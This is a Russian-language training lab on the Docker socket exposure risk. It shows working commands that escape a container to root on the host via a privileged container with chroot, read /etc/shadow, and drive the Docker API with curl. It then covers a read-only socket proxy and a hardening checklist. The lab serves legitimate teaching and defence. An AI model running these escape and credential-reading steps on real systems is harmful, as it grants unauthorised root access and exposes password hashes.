# Упражнение 2 — Docker Socket Exposed

> 🔴 **Только учебная VM / WSL2.** Монтирование `docker.sock` = root на хосте.

## Цель

Показать, что монтирование `/var/run/docker.sock` в контейнер отдаёт полный
контроль над Docker-хостом — даже без установленного внутри Docker CLI.

## Контекст: зачем вообще монтируют сокет

| Инструмент | Зачем ему сокет |
|------------|-----------------|
| Jenkins / GitLab Runner | собирать образы в CI (docker-in-docker) |
| Portainer | веб-UI для управления контейнерами |
| Traefik | автоматически находить новые контейнеры-бэкенды |
| Watchtower | авто-обновление контейнеров |

Каждый такой контейнер — потенциальная точка входа: скомпрометировав его,
атакующий получает сокет, а сокет = daemon = root на хосте.

**Цепочка:** контейнер → `docker.sock` → Docker Daemon (root) → хост.

---

## Задание 1. Разведка изнутри (5 мин)

```bash
docker run -it --rm \
  -v /var/run/docker.sock:/var/run/docker.sock \
  docker:cli sh
```

Внутри контейнера у вас теперь полный API хоста:

```bash
docker ps            # все контейнеры хоста
docker images        # все образы хоста
docker info | head   # инфо о daemon
```

**Вопрос:** вы видите в `docker ps` свой собственный контейнер. Почему?

---

## Задание 2. Побег на хост (5 мин)

Не выходя из контейнера задания 1, запустите привилегированный контейнер с
корнем хоста и «переедьте» в него:

```bash
docker run -it --rm --privileged -v /:/host alpine chroot /host sh
```

Докажите, что вы на хосте:

```bash
hostname
cat /etc/shadow | head -3
exit   # из chroot-контейнера
exit   # из docker:cli контейнера
```

---

## Задание 3. Атака через чистый HTTP API (без Docker CLI)

Главный тезис: **CLI не нужен**. Сокет — это HTTP API, достаточно `curl`.

```bash
docker run -it --rm \
  -v /var/run/docker.sock:/var/run/docker.sock \
  alpine sh

apk add -q curl

# Список контейнеров хоста напрямую через API-сокет:
curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json | head -c 500
echo

# Список образов:
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json | head -c 500
echo
exit
```

> ⚠️ Обратите внимание на путь: `--unix-socket /var/run/docker.sock`.
> (В исходных методичках часто встречается опечатка `/var/sock/...` — не сработает.)

**Вывод:** нет CLI — не проблема. Есть сокет — есть полный контроль.

---

## Задание 4. Защита — Docker Socket Proxy

Если сервису действительно нужен сокет (Traefik, Watchtower) — дайте ему
**read-only прокси**, который пропускает только безопасные GET-эндпоинты.

Поднимите прокси из этой директории:

```bash
docker compose up -d
```

Проверьте: чтение работает, а создание контейнеров — заблокировано:

```bash
# ✅ read-only — работает:
curl -s http://localhost:2375/containers/json | head -c 200; echo

# ❌ создание контейнера — 403 Forbidden:
curl -s -o /dev/null -w "%{http_code}\n" -X POST \
  http://localhost:2375/containers/create \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["cat","/etc/shadow"]}'
```

Уберите за собой:

```bash
docker compose down
```

---

## Защита: чек-лист

- [ ] Не монтировать `docker.sock` без крайней необходимости.
- [ ] Нужен для одного сервиса → **socket-proxy** (read-only, whitelist эндпоинтов).
- [ ] Не открывать TCP `2375` (без TLS) — тем более наружу.
- [ ] Нужен удалённый доступ → TLS mutual-auth (`2376`) или SSH-контекст
      (`docker context create --docker host=ssh://user@host`).
- [ ] Для сборки в CI → **Kaniko / Buildah / BuildKit** (не требуют `docker.sock`).
- [ ] Аудит своих компоуз-файлов: `grep -rn "docker.sock" .`
